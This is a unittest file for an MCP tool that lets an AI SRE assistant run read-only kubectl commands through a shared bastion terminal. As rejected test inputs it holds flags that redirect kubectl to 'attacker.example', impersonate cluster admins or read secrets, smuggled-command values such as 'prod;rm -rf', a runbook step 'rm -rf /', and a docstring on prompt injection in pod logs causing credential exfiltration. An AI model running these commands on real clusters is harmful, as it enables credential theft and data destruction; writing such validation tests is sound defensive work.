#!/usr/bin/env python3
"""Tests for sre_kubectl_mcp.py's shared-terminal bridge protocol
(`fm/cockpit-sre-lead-shared-terminal`).

Run with: python3 -m unittest test_sre_kubectl_mcp -v
(from `native/Scripts/`, or `python3 -m unittest native.Scripts.test_sre_kubectl_mcp -v`
from the repo root).

No third-party test runner is set up for this standalone stdlib script, so
this file is plain `unittest` and can run with only a system Python 3.

This script no longer builds or runs any `ssh`/`subprocess` command itself -
that whole model (a second SSH connection, `become_user`/`startup_snippet`
escalation) was removed. All it does now is write a `request-<id>.json` file
and poll for a `response-<id>.json` file - the Swift-side half of that
protocol (`SRELeadBridge.swift`) has its own tests
(`SRELeadBridgeSelfTest.swift`, run via `FM_RUN_SRE_LEAD_BRIDGE_TESTS=1`).
This file covers, on the Python side:
  - write-verb refusal and character-allowlist validation, unaffected by the
    execution-model change
  - the request file is written atomically (via a `.tmp` + `os.rename`) and
    contains exactly the validated, shell-quoted kubectl command line
  - polling behavior: a response that appears after a short delay is picked
    up and returned verbatim; a response that never appears within the
    timeout produces a clear timeout error and cleans up the stale request
    file

`fm/grandline-sre-lead-runbook-execution` added `RunbookExecutionTests`
below, covering the second MCP tool, `run_runbook`: finding a runbook by
title, refusing a runbook by name the moment any one step fails the exact
same `_validate_args` check `kubectl_readonly` uses (asserting nothing is
ever written to the bridge directory in that case), and running every step
of an all-compliant runbook sequentially through the bridge.
"""

import json
import os
import sys
import tempfile
import threading
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import sre_kubectl_mcp as mcp  # noqa: E402


def _write_response(bridge_dir, request_id, payload):
    """Answer a bridge request the way `SRELeadBridge.writeResponse` does:
    write a `.tmp` file, then rename it into place. A plain `open(..., "w")`
    makes the response path exist, empty, before any JSON is in it, and the
    poll loop can read it in that window - which is how
    `test_response_arriving_just_before_timeout_is_still_picked_up` flaked in
    CI with "Expecting value: line 1 column 1 (char 0)"."""
    final = os.path.join(bridge_dir, f"response-{request_id}.json")
    tmp = final + ".tmp"
    with open(tmp, "w") as f:
        json.dump(payload, f)
    os.rename(tmp, final)


class _BridgeResponder:
    """Plays `SRELeadBridge` on a background thread for the duration of a
    `with` block: claims (deletes) each request file, as
    `nextPendingRequest` does, and answers it with `answer(index, request)`.

    It has no deadline of its own. The hand-rolled responders it replaced
    gave up after 5s of wall clock, so a starved thread on a loaded runner
    missed the request and the call under test waited out its own 30s
    timeout - measured once in 100 loaded runs, on
    `test_fully_compliant_runbook_runs_every_step_in_order`. This one runs
    exactly as long as the call it is answering, and an assertion raised in
    `answer` fails the test rather than dying with the thread."""

    def __init__(self, bridge_dir, answer, limit=None):
        self._bridge_dir = bridge_dir
        self._answer = answer
        self._limit = limit
        self._stop = threading.Event()
        self._thread = threading.Thread(target=self._run)
        self._error = None
        self.answered = 0

    def __enter__(self):
        self._thread.start()
        return self

    def __exit__(self, *exc):
        self._stop.set()
        self._thread.join()
        if self._error is not None and exc[0] is None:
            raise self._error
        return False

    def _run(self):
        try:
            while not self._stop.is_set() and (self._limit is None or self.answered < self._limit):
                reqs = sorted(f for f in os.listdir(self._bridge_dir)
                              if f.startswith("request-") and f.endswith(".json"))
                if reqs:
                    path = os.path.join(self._bridge_dir, reqs[0])
                    with open(path) as f:
                        request = json.load(f)
                    os.remove(path)
                    response = self._answer(self.answered, request)
                    _write_response(self._bridge_dir, reqs[0][len("request-"):-len(".json")], response)
                    self.answered += 1
                self._stop.wait(0.02)
        except BaseException as e:  # noqa: BLE001 - re-raised on the test's thread
            self._error = e


class _FakeClock:
    """Stands in for `mcp._now` / `mcp._sleep`, so the poll loop's timeout is
    driven by simulated time rather than by real sleeps on a loaded runner.
    `at(t, action)` runs `action` the moment simulated time reaches `t`,
    including partway through a sleep."""

    def __init__(self):
        self.now = 0.0
        self.sleeps = []
        self._scheduled = []

    def at(self, t, action):
        self._scheduled.append((t, action))

    def time(self):
        return self.now

    def sleep(self, seconds):
        self.sleeps.append(seconds)
        end = self.now + seconds
        for t, action in sorted(self._scheduled, key=lambda pair: pair[0]):
            if self.now < t <= end:
                self.now = t
                action()
        self._scheduled = [(t, a) for t, a in self._scheduled if t > end]
        self.now = end


class ValidationTests(unittest.TestCase):
    """Unaffected by the execution-model change - re-run to prove it stayed that way."""

    def test_rejects_non_readonly_verb(self):
        err = mcp._validate_args("delete", ["pod/foo"])
        self.assertIsNotNone(err)
        self.assertIn("delete", err)

    def test_rejects_smuggled_write_verb_in_arg(self):
        err = mcp._validate_args("get", ["pods;", "kubectl apply -f x.yaml"])
        self.assertIsNotNone(err)

    def test_rejects_disallowed_characters(self):
        err = mcp._validate_args("get", ["pods`whoami`"])
        self.assertIsNotNone(err)
        self.assertIn("disallowed", err)

    def test_accepts_plain_readonly_args(self):
        err = mcp._validate_args("get", ["pods", "-n", "raas-preprod", "-o", "wide"])
        self.assertIsNone(err)


class ConnectionAndIdentityFlagTests(unittest.TestCase):
    """S2 (review security finding): the verb allowlist said what kubectl may
    DO and nothing about WHERE or AS WHOM.

    Every case below passed `_validate_args` before the fix - measured, all
    eight of the report's shapes returned `None`. The command is typed into
    the captain's already-authenticated bastion shell, so `--server` plus
    `--insecure-skip-tls-verify` is a credential exfiltration primitive that
    a prompt injection in pod logs can reach.
    """

    DANGEROUS = [
        ["pods", "--server=https://attacker.example"],
        ["pods", "--server", "https://attacker.example"],
        ["pods", "-s", "https://attacker.example"],
        ["pods", "--kubeconfig=/tmp/evil.yaml"],
        ["pods", "--token=eyJhbGciOi"],
        ["pods", "--token", "eyJhbGciOi"],
        ["pods", "--insecure-skip-tls-verify"],
        ["pods", "--as=system:admin"],
        ["pods", "--as-group=system:masters"],
        ["pods", "--as-uid=0"],
        ["pods", "--certificate-authority=/tmp/ca.crt"],
        ["pods", "--client-certificate=/tmp/c.crt"],
        ["pods", "--client-key=/tmp/c.key"],
        ["pods", "--tls-server-name=attacker.example"],
        ["pods", "--username=admin"],
        ["pods", "--password=hunter2"],
    ]

    def test_every_dangerous_flag_is_refused(self):
        for args in self.DANGEROUS:
            with self.subTest(args=args):
                err = mcp._validate_args("get", args)
                self.assertIsNotNone(err, f"{args} was allowed through")
                self.assertIn("connects or who it authenticates as", err)

    def test_the_flag_is_matched_case_insensitively(self):
        self.assertIsNotNone(mcp._validate_args("get", ["pods", "--Server=https://x"]))

    def test_ordinary_readonly_flags_still_pass(self):
        # The discriminating half: a denylist that refused these would be a
        # check that cannot fail usefully, because the tool would be dead.
        for args in (
            ["pods", "-n", "raas-preprod", "-o", "wide"],
            ["pods", "-l", "app=api"],
            ["pods", "--all-namespaces"],
            ["pods", "-o", "jsonpath={.items[*].metadata.name}"],
            ["deploy/api", "--tail=100"],
            ["nodes", "--sort-by=.metadata.name"],
            ["--field-selector=type=Warning"],
        ):
            with self.subTest(args=args):
                self.assertIsNone(mcp._validate_args("get", args))

    def test_a_namespace_that_looks_like_a_flag_is_refused(self):
        # `namespace` is a separate parameter and never reaches
        # `_validate_args`, so it needs its own guard - kubectl's own parser
        # would otherwise take `-n --server=x` as the namespace value and the
        # shape is one typo away from being read as a flag.
        out = mcp._run_kubectl("get", ["pods"], "--server=https://attacker.example")
        self.assertFalse(out["ok"])
        self.assertIn("may not start with", out["error"])


class SecretsResourceTests(unittest.TestCase):
    """S2's other half: `kubectl get secrets -o yaml` is a read-only verb that
    puts every secret in the cluster into the model transcript."""

    def test_the_secrets_resource_is_refused_in_every_spelling(self):
        for args in (
            ["secrets"],
            ["secrets", "-o", "yaml"],
            ["secret"],
            ["secret/db-password", "-o", "json"],
            ["secrets/db-password"],
            ["secrets.v1.", "-o", "json"],
            ["SECRETS"],
        ):
            with self.subTest(args=args):
                err = mcp._validate_args("get", args)
                self.assertIsNotNone(err, f"{args} was allowed through")
                self.assertIn("secrets", err)

    def test_describe_and_logs_are_covered_too(self):
        self.assertIsNotNone(mcp._validate_args("describe", ["secret/db-password"]))

    def test_a_comma_joined_resource_list_is_checked_member_by_member(self):
        # R5-SEC-01: the head of `pods,secrets` used to be the whole string,
        # so a secret hid behind any harmless resource in front of it.
        for args in (
            ["pods,secrets", "-o", "yaml"],
            ["pods,secret/db-password"],
            ["configmaps,Secrets.v1."],
        ):
            with self.subTest(args=args):
                err = mcp._validate_args("get", args)
                self.assertIsNotNone(err, f"{args} was allowed through")
                self.assertIn("secrets", err)

    def test_raw_api_paths_are_refused(self):
        # R5-SEC-01: `--raw` names an API path, so the resource check never
        # sees `secrets` in it at all.
        for args in (
            ["--raw", "/api/v1/secrets"],
            ["--raw=/api/v1/namespaces/prod/secrets"],
            ["--RAW=/healthz"],
        ):
            with self.subTest(args=args):
                err = mcp._validate_args("get", args)
                self.assertIsNotNone(err, f"{args} was allowed through")
                self.assertIn("--raw", err)

    def test_a_comma_joined_list_without_a_secret_still_passes(self):
        self.assertIsNone(mcp._validate_args("get", ["pods,services", "-n", "raas-preprod"]))
        self.assertIsNone(mcp._validate_args("get", ["deploy,sealedsecrets"]))

    def test_a_resource_that_merely_contains_the_word_still_passes(self):
        # Discriminating power: the check is on the resource head, not a
        # substring, or `sealedsecrets` and a `-l app=secrets-operator`
        # selector would both be collateral.
        self.assertIsNone(mcp._validate_args("get", ["sealedsecrets"]))
        self.assertIsNone(mcp._validate_args("get", ["pods", "-l", "app=secrets-operator"]))

    def test_a_refused_secrets_read_never_writes_a_request_file(self):
        with tempfile.TemporaryDirectory() as d:
            os.environ["SRE_LEAD_BRIDGE_DIR"] = d
            try:
                out = mcp._run_kubectl("get", ["secrets", "-o", "yaml"], "")
                self.assertFalse(out["ok"])
                self.assertEqual(os.listdir(d), [])
            finally:
                os.environ.pop("SRE_LEAD_BRIDGE_DIR", None)


class ConfigSubcommandTests(unittest.TestCase):
    """`fm/grandline-k8s-context-badge`: `config` is allowed only for its two
    read-only subcommands, `get-contexts` and `current-context` - every real
    write form (`use-context`, `set-context`, `delete-context`,
    `rename-context`, `set`, `unset`) must stay refused even though none of
    them are stopped by `_SAFE_CHARS` or the smuggled-write-verb guard
    (neither check has anything to do with `config`'s own subcommand
    vocabulary), so this is the one place proving the dedicated
    `_CONFIG_READONLY_SUBCOMMANDS` check actually does the job."""

    def test_accepts_get_contexts(self):
        self.assertIsNone(mcp._validate_args("config", ["get-contexts"]))

    def test_accepts_current_context(self):
        self.assertIsNone(mcp._validate_args("config", ["current-context"]))

    def test_rejects_use_context(self):
        err = mcp._validate_args("config", ["use-context", "prod"])
        self.assertIsNotNone(err)
        self.assertIn("use-context", err)

    def test_rejects_set_context(self):
        err = mcp._validate_args("config", ["set-context", "--current", "--namespace=prod"])
        self.assertIsNotNone(err)

    def test_rejects_delete_context(self):
        err = mcp._validate_args("config", ["delete-context", "prod"])
        self.assertIsNotNone(err)

    def test_rejects_rename_context(self):
        err = mcp._validate_args("config", ["rename-context", "old", "new"])
        self.assertIsNotNone(err)

    def test_rejects_bare_set_and_unset(self):
        self.assertIsNotNone(mcp._validate_args("config", ["set", "current-context", "prod"]))
        self.assertIsNotNone(mcp._validate_args("config", ["unset", "current-context"]))

    def test_rejects_get_contexts_with_extra_arguments(self):
        # Even an apparently-harmless extra flag is refused: the allowlist is
        # "exactly this one token", not "starts with this token".
        err = mcp._validate_args("config", ["get-contexts", "-o", "name"])
        self.assertIsNotNone(err)

    def test_rejects_current_context_with_a_positional_argument(self):
        err = mcp._validate_args("config", ["current-context", "extra"])
        self.assertIsNotNone(err)

    def test_rejects_config_with_no_subcommand_at_all(self):
        err = mcp._validate_args("config", [])
        self.assertIsNotNone(err)

    def test_config_is_now_a_listed_allowed_verb(self):
        self.assertIn("config", mcp._ALLOWED_VERBS)

    def test_tool_schema_advertises_config_as_a_subcommand_choice(self):
        schema = mcp._tool_schema()
        self.assertIn("config", schema["inputSchema"]["properties"]["subcommand"]["enum"])


class BridgeRequestTests(unittest.TestCase):
    """Assert the request file's exact shape and that validation runs before
    any file is ever written."""

    def setUp(self):
        import tempfile
        self._tmpdir_ctx = tempfile.TemporaryDirectory()
        self.bridge_dir = self._tmpdir_ctx.name
        self._old_env = os.environ.get("SRE_LEAD_BRIDGE_DIR")
        os.environ["SRE_LEAD_BRIDGE_DIR"] = self.bridge_dir

    def tearDown(self):
        if self._old_env is None:
            os.environ.pop("SRE_LEAD_BRIDGE_DIR", None)
        else:
            os.environ["SRE_LEAD_BRIDGE_DIR"] = self._old_env
        self._tmpdir_ctx.cleanup()

    def _requests(self):
        return [f for f in os.listdir(self.bridge_dir) if f.startswith("request-") and f.endswith(".json")]

    def test_invalid_command_never_writes_a_request_file(self):
        outcome = mcp._run_kubectl("delete", ["pod/foo"], None)
        self.assertFalse(outcome["ok"])
        self.assertIn("delete", outcome["error"])
        self.assertEqual(self._requests(), [])

    def test_config_use_context_never_writes_a_request_file(self):
        # `fm/grandline-k8s-context-badge`: a write form of `config` reaches
        # `_run_kubectl` exactly like any other refused command would, and
        # must be stopped here too - not just at `_validate_args` in
        # isolation (`ConfigSubcommandTests` above already covers that).
        outcome = mcp._run_kubectl("config", ["use-context", "prod"], None)
        self.assertFalse(outcome["ok"])
        self.assertIn("use-context", outcome["error"])
        self.assertEqual(self._requests(), [])

    def test_config_get_contexts_runs_through_the_bridge_end_to_end(self):
        fake_output = (
            "CURRENT   NAME           CLUSTER        AUTHINFO   NAMESPACE\n"
            "*         preprod-eks    preprod-eks    aws        raas-uat\n"
            "          dev-eks        dev-eks        aws        default\n"
        )

        def answer(_, request):
            self.assertEqual(request["command"], "kubectl config get-contexts")
            return {"ok": True, "output": fake_output}

        with _BridgeResponder(self.bridge_dir, answer):
            outcome = mcp._run_kubectl("config", ["get-contexts"], None)

        self.assertTrue(outcome["ok"], outcome)
        self.assertIn("preprod-eks", outcome["output"])
        self.assertEqual(self._requests(), [])

    def test_writes_exactly_one_request_file_with_the_quoted_command(self):
        # Answer the request from a background thread so `_run_kubectl`'s
        # poll loop (which runs on this thread) doesn't block forever.
        def answer(_, request):
            self.assertEqual(request["command"], "kubectl get pods -n raas-preprod")
            return {"ok": True, "output": "pod/api-1   1/1   Running"}

        with _BridgeResponder(self.bridge_dir, answer) as responder:
            outcome = mcp._run_kubectl("get", ["pods", "-n", "raas-preprod"], None)

        self.assertEqual(responder.answered, 1)
        self.assertTrue(outcome["ok"], outcome)
        self.assertEqual(outcome["output"], "pod/api-1   1/1   Running")
        # The request file is removed once the response is read.
        self.assertEqual(self._requests(), [])

    def test_namespace_flag_is_folded_into_the_command_string(self):
        captured = {}

        def answer(_, request):
            captured["command"] = request["command"]
            return {"ok": True, "output": ""}

        with _BridgeResponder(self.bridge_dir, answer):
            mcp._run_kubectl("logs", ["pod/api-7f9", "--previous"], "prod")

        self.assertEqual(captured.get("command"), "kubectl logs -n prod pod/api-7f9 --previous")

    def test_rejects_disallowed_characters_in_namespace(self):
        outcome = mcp._run_kubectl("get", ["pods"], "prod;rm -rf")
        self.assertFalse(outcome["ok"])
        self.assertIn("disallowed", outcome["error"])
        self.assertEqual(self._requests(), [])

    def test_missing_bridge_dir_env_var_fails_cleanly(self):
        del os.environ["SRE_LEAD_BRIDGE_DIR"]
        outcome = mcp._run_kubectl("get", ["pods"], None)
        self.assertFalse(outcome["ok"])
        self.assertIn("SRE_LEAD_BRIDGE_DIR", outcome["error"])


class EvidenceNumberTests(unittest.TestCase):
    """Phase 3 of the SRE Lead redesign: the bridge's evidence number reaches
    the model as `evidence` plus a `cite_as` token, and only a sound one does."""

    def setUp(self):
        import tempfile
        self._tmpdir_ctx = tempfile.TemporaryDirectory()
        self.bridge_dir = self._tmpdir_ctx.name
        self._old_env = os.environ.get("SRE_LEAD_BRIDGE_DIR")
        os.environ["SRE_LEAD_BRIDGE_DIR"] = self.bridge_dir

    def tearDown(self):
        if self._old_env is None:
            os.environ.pop("SRE_LEAD_BRIDGE_DIR", None)
        else:
            os.environ["SRE_LEAD_BRIDGE_DIR"] = self._old_env
        self._tmpdir_ctx.cleanup()

    def _run_with(self, response):
        with _BridgeResponder(self.bridge_dir, lambda _, __: response):
            return mcp._run_kubectl("get", ["pods"], "payments")

    def test_a_numbered_result_carries_its_cite_as_token(self):
        outcome = self._run_with({"ok": True, "output": "api-1 0/1 CrashLoopBackOff", "evidence": 3})
        self.assertEqual(outcome["evidence"], 3)
        self.assertEqual(outcome["cite_as"], "[3]")
        self.assertEqual(outcome["output"], "api-1 0/1 CrashLoopBackOff")

    def test_a_result_with_no_number_gets_no_token(self):
        outcome = self._run_with({"ok": True, "output": "x"})
        self.assertNotIn("evidence", outcome)
        self.assertNotIn("cite_as", outcome)

    def test_a_malformed_number_is_dropped_rather_than_passed_on(self):
        for bad in ["3", 0, -1, 2.5, True, None, [3]]:
            outcome = self._run_with({"ok": True, "output": "x", "evidence": bad, "cite_as": "[9]"})
            self.assertNotIn("evidence", outcome, bad)
            self.assertNotIn("cite_as", outcome, bad)

    def test_a_failed_run_is_never_citable(self):
        outcome = self._run_with({"ok": False, "error": "busy", "evidence": 4})
        self.assertNotIn("evidence", outcome)
        self.assertNotIn("cite_as", outcome)

    def test_each_runbook_step_carries_its_own_number(self):
        steps = iter([1, 2])
        outcome = None
        import tempfile
        with tempfile.TemporaryDirectory() as runbooks:
            with open(os.path.join(runbooks, "latency.md"), "w") as f:
                f.write("# API latency\n\n```\nkubectl get pods -n payments\nkubectl top pods -n payments\n```\n")
            old = os.environ.get("SRE_LEAD_RUNBOOKS_DIR")
            os.environ["SRE_LEAD_RUNBOOKS_DIR"] = runbooks
            try:
                with _BridgeResponder(self.bridge_dir,
                                      lambda _, __: {"ok": True, "output": "x", "evidence": next(steps)}):
                    outcome = mcp._run_runbook("API latency")
            finally:
                if old is None:
                    os.environ.pop("SRE_LEAD_RUNBOOKS_DIR", None)
                else:
                    os.environ["SRE_LEAD_RUNBOOKS_DIR"] = old
        self.assertTrue(outcome["ok"], outcome)
        self.assertEqual([s["cite_as"] for s in outcome["steps"]], ["[1]", "[2]"])

    def test_the_tool_description_tells_the_model_how_to_cite(self):
        self.assertIn("cite_as", mcp._tool_schema()["description"])
        self.assertIn("sre-evidence", mcp._tool_schema()["description"])


class BridgeTimeoutTests(unittest.TestCase):
    """A response that never appears must time out cleanly, not hang, and
    must not leave a stale request file behind. A response that lands before
    the deadline - even during the poll loop's last sleep - must still be
    returned.

    These run on `_FakeClock`, not real sleeps. The earlier versions raced a
    background thread against `time.sleep`, and failed under CPU load in two
    ways: the thread could look for the request once, before it existed (or
    while only its `.tmp` was there), and give up; or its non-atomic write
    could be read while still empty."""

    _TIMEOUT = 1.0
    _POLL = 0.3

    def setUp(self):
        import tempfile
        from unittest import mock
        self._tmpdir_ctx = tempfile.TemporaryDirectory()
        self.bridge_dir = self._tmpdir_ctx.name
        self._old_env = os.environ.get("SRE_LEAD_BRIDGE_DIR")
        os.environ["SRE_LEAD_BRIDGE_DIR"] = self.bridge_dir

        self.clock = _FakeClock()
        for name, value in (("_now", self.clock.time), ("_sleep", self.clock.sleep),
                            ("_TIMEOUT_SECONDS", self._TIMEOUT),
                            ("_POLL_INTERVAL_SECONDS", self._POLL)):
            patcher = mock.patch.object(mcp, name, value)
            patcher.start()
            self.addCleanup(patcher.stop)

    def tearDown(self):
        if self._old_env is None:
            os.environ.pop("SRE_LEAD_BRIDGE_DIR", None)
        else:
            os.environ["SRE_LEAD_BRIDGE_DIR"] = self._old_env
        self._tmpdir_ctx.cleanup()

    def _requests(self):
        return [f for f in os.listdir(self.bridge_dir) if f.startswith("request-") and f.endswith(".json")]

    def _respond_at(self, t, output):
        """Answer the one pending request when simulated time reaches `t`."""
        answered = []

        def respond():
            reqs = self._requests()
            self.assertEqual(len(reqs), 1, reqs)
            _write_response(self.bridge_dir, reqs[0][len("request-"):-len(".json")],
                            {"ok": True, "output": output})
            answered.append(self.clock.now)

        self.clock.at(t, respond)
        return answered

    def test_times_out_and_cleans_up_the_request_file(self):
        outcome = mcp._run_kubectl("get", ["pods"], None)

        self.assertFalse(outcome["ok"])
        self.assertIn("timed out", outcome["error"])
        self.assertEqual(self._requests(), [])
        # It waited the whole timeout and no longer: the last sleep is cut
        # short to land exactly on the deadline.
        self.assertAlmostEqual(self.clock.now, self._TIMEOUT)

    def test_response_arriving_just_before_timeout_is_still_picked_up(self):
        # 0.95 falls inside the final sleep (0.9 -> 1.0), after the last
        # in-loop check and before the deadline. Guard the fixture: if the
        # timings drift so 0.95 is no longer in that window, this stops
        # testing the boundary.
        last_check = (self._TIMEOUT // self._POLL) * self._POLL
        arrival = 0.95
        self.assertLess(last_check, arrival)
        self.assertLess(arrival, self._TIMEOUT)
        answered = self._respond_at(arrival, "node-1   Ready")

        outcome = mcp._run_kubectl("get", ["nodes"], None)

        self.assertEqual(len(answered), 1)
        self.assertTrue(outcome["ok"], outcome)
        self.assertEqual(outcome["output"], "node-1   Ready")
        # The response file was consumed, not left behind.
        self.assertEqual([f for f in os.listdir(self.bridge_dir) if f.startswith("response-")], [])

    def test_response_arriving_after_the_deadline_is_not_waited_for(self):
        answered = self._respond_at(self._TIMEOUT + 0.05, "too late")

        outcome = mcp._run_kubectl("get", ["nodes"], None)

        self.assertFalse(outcome["ok"])
        self.assertIn("timed out", outcome["error"])
        self.assertEqual(answered, [])
        self.assertEqual(self._requests(), [])


class RunbookExecutionTests(unittest.TestCase):
    """`run_runbook`: lookup by title, validate-everything-before-running-
    anything, and sequential execution through the same bridge."""

    def setUp(self):
        import tempfile
        self._runbooks_ctx = tempfile.TemporaryDirectory()
        self.runbooks_dir = self._runbooks_ctx.name
        self._bridge_ctx = tempfile.TemporaryDirectory()
        self.bridge_dir = self._bridge_ctx.name
        self._old_runbooks_env = os.environ.get("SRE_LEAD_RUNBOOKS_DIR")
        self._old_bridge_env = os.environ.get("SRE_LEAD_BRIDGE_DIR")
        os.environ["SRE_LEAD_RUNBOOKS_DIR"] = self.runbooks_dir
        os.environ["SRE_LEAD_BRIDGE_DIR"] = self.bridge_dir

    def tearDown(self):
        for key, old in (("SRE_LEAD_RUNBOOKS_DIR", self._old_runbooks_env),
                          ("SRE_LEAD_BRIDGE_DIR", self._old_bridge_env)):
            if old is None:
                os.environ.pop(key, None)
            else:
                os.environ[key] = old
        self._runbooks_ctx.cleanup()
        self._bridge_ctx.cleanup()

    def _write_runbook(self, filename, content):
        with open(os.path.join(self.runbooks_dir, filename), "w") as f:
            f.write(content)

    def _requests(self):
        return [f for f in os.listdir(self.bridge_dir) if f.startswith("request-") and f.endswith(".json")]

    def _respond_to_n_requests(self, n, output_for=lambda i: f"output-{i}"):
        """A `_BridgeResponder` that answers up to `n` requests in order, each
        with `{"ok": true, "output": output_for(i)}`."""
        return _BridgeResponder(
            self.bridge_dir, lambda i, _: {"ok": True, "output": output_for(i)}, limit=n)

    def _events(self):
        return [f for f in os.listdir(self.bridge_dir) if f.startswith("event-") and f.endswith(".json")]

    def _read_events(self):
        out = []
        for name in sorted(self._events()):
            with open(os.path.join(self.bridge_dir, name)) as f:
                out.append(json.load(f))
        return out

    def test_no_runbooks_dir_env_fails_cleanly(self):
        del os.environ["SRE_LEAD_RUNBOOKS_DIR"]
        outcome = mcp._run_runbook("anything")
        self.assertFalse(outcome["ok"])
        self.assertIn("SRE_LEAD_RUNBOOKS_DIR", outcome["error"])

    def test_no_matching_runbook(self):
        self._write_runbook("unrelated.md", "# Something else\n\n```\nkubectl get pods\n```\n")
        outcome = mcp._run_runbook("API latency spike")
        self.assertFalse(outcome["ok"])
        self.assertIn("no runbook found", outcome["error"])

    def test_ambiguous_runbook_name_is_refused(self):
        self._write_runbook("a.md", "# Database Incident - primary\n\n```\nkubectl get pods\n```\n")
        self._write_runbook("b.md", "# Database Incident - replica\n\n```\nkubectl get pods\n```\n")
        outcome = mcp._run_runbook("database incident")
        self.assertFalse(outcome["ok"])
        self.assertIn("multiple runbooks", outcome["error"])
        self.assertEqual(self._requests(), [])

    def test_runbook_with_one_disallowed_step_is_refused_by_name_with_no_steps_run(self):
        self._write_runbook("restart-api.md", (
            "# Restart the API\n\n"
            "```\n"
            "kubectl get pods -n prod\n"
            "kubectl rollout restart deployment/api -n prod\n"
            "kubectl get pods -n prod\n"
            "```\n"
        ))
        outcome = mcp._run_runbook("Restart the API")
        self.assertFalse(outcome["ok"])
        self.assertTrue(outcome.get("refused"))
        self.assertEqual(outcome["runbook"], "Restart the API")
        self.assertEqual(outcome["failed_step"], 2)
        self.assertIn("rollout", outcome["error"])
        self.assertIn("No steps were run", outcome["error"])
        # Not one step was ever sent to the shared terminal - including the
        # earlier, individually-valid `kubectl get pods` step before it.
        self.assertEqual(self._requests(), [])

    def test_runbook_with_a_non_kubectl_line_is_refused(self):
        self._write_runbook("mixed.md", (
            "# Mixed Steps\n\n"
            "```\n"
            "kubectl get pods -n prod\n"
            "rm -rf /\n"
            "```\n"
        ))
        outcome = mcp._run_runbook("Mixed Steps")
        self.assertFalse(outcome["ok"])
        self.assertTrue(outcome.get("refused"))
        self.assertIn("not a kubectl command", outcome["error"])
        self.assertEqual(self._requests(), [])

    # F8 (incident mode): the summary event `_run_runbook` drops for
    # `SRELeadBridge` to pick up. Purely a notification - it must never
    # change what the tool returns, and it must never carry command text or
    # output, only the runbook's own title and step counts.

    def test_a_completed_runbook_emits_one_summary_event(self):
        self._write_runbook("green.md", (
            "# All Green\n\n"
            "```\n"
            "kubectl get pods -n prod\n"
            "kubectl get nodes\n"
            "```\n"
        ))
        with self._respond_to_n_requests(2):
            outcome = mcp._run_runbook("All Green")
        self.assertTrue(outcome["ok"])

        events = self._read_events()
        self.assertEqual(len(events), 1, "exactly one summary event per run")
        event = events[0]
        self.assertEqual(event["kind"], "runbook_run")
        self.assertEqual(event["runbook"], "All Green")
        self.assertEqual(event["ran"], 2)
        self.assertEqual(event["total"], 2)
        self.assertTrue(event["ok"])
        self.assertFalse(event["refused"])
        # No command text and no output ever crosses this boundary.
        blob = json.dumps(event)
        self.assertNotIn("kubectl", blob)
        self.assertNotIn("output-", blob)

    def test_a_refused_runbook_emits_a_refused_event_and_still_runs_nothing(self):
        self._write_runbook("bad.md", (
            "# Bad Runbook\n\n"
            "```\n"
            "kubectl get pods -n prod\n"
            "kubectl delete pod api-1 -n prod\n"
            "```\n"
        ))
        outcome = mcp._run_runbook("Bad Runbook")
        self.assertFalse(outcome["ok"])
        self.assertEqual(self._requests(), [], "a refusal must still run nothing")

        events = self._read_events()
        self.assertEqual(len(events), 1)
        self.assertTrue(events[0]["refused"])
        self.assertFalse(events[0]["ok"])
        self.assertEqual(events[0]["ran"], 0)
        self.assertEqual(events[0]["total"], 2)

    def test_event_emission_never_breaks_the_tool_when_the_bridge_dir_is_gone(self):
        self._write_runbook("green2.md", "# Green Two\n\n```\nkubectl get pods\n```\n")
        del os.environ["SRE_LEAD_BRIDGE_DIR"]
        # The run itself fails for the obvious reason (no bridge), but the
        # emitter must swallow its own failure rather than raising over it.
        outcome = mcp._run_runbook("Green Two")
        self.assertFalse(outcome["ok"])
        self.assertEqual(outcome["runbook"], "Green Two")

    def test_fully_compliant_runbook_runs_every_step_in_order(self):
        self._write_runbook("api-latency-spike.md", (
            "# API latency spike\n\n"
            "Investigate elevated p99 latency.\n\n"
            "```\n"
            "kubectl get pods -n prod\n"
            "$ kubectl describe pod api-1 -n prod\n"
            "kubectl logs pod/api-1 -n prod --previous\n"
            "```\n"
        ))
        with self._respond_to_n_requests(3):
            outcome = mcp._run_runbook("api latency spike")

        self.assertTrue(outcome["ok"], outcome)
        self.assertEqual(outcome["runbook"], "API latency spike")
        self.assertEqual(len(outcome["steps"]), 3)
        self.assertEqual(outcome["steps"][0]["command"], "kubectl get pods -n prod")
        self.assertEqual(outcome["steps"][1]["command"], "kubectl describe pod api-1 -n prod")
        self.assertEqual(outcome["steps"][2]["command"], "kubectl logs pod/api-1 -n prod --previous")
        for i, step in enumerate(outcome["steps"]):
            self.assertTrue(step["ok"], step)
            self.assertEqual(step["output"], f"output-{i}")

    def test_matches_runbook_by_title_not_filename(self):
        self._write_runbook("some-internal-slug-123.md", "# Restart the API\n\n```\nkubectl get pods\n```\n")
        found, error = mcp._find_runbook("restart the api")
        self.assertIsNone(error)
        self.assertEqual(found[0], "Restart the API")

    def test_extract_command_lines_ignores_prose_and_comments_outside_fences(self):
        content = (
            "# Some Runbook\n\n"
            "kubectl get pods\n"  # outside a fence - prose, not a step
            "```\n"
            "# a comment, not a command\n"
            "\n"
            "kubectl get pods -n prod\n"
            "```\n"
            "kubectl get nodes\n"  # outside a fence again
        )
        self.assertEqual(mcp._extract_command_lines(content), ["kubectl get pods -n prod"])

    def test_execution_stops_at_first_bridge_failure(self):
        self._write_runbook("two-steps.md", (
            "# Two Steps\n\n"
            "```\n"
            "kubectl get pods -n prod\n"
            "kubectl get nodes\n"
            "```\n"
        ))

        with _BridgeResponder(self.bridge_dir, lambda i, _: {"ok": False, "error": "busy"}, limit=1):
            outcome = mcp._run_runbook("Two Steps")

        self.assertFalse(outcome["ok"])
        self.assertEqual(len(outcome["steps"]), 1)
        self.assertFalse(outcome["steps"][0]["ok"])


if __name__ == "__main__":
    unittest.main()
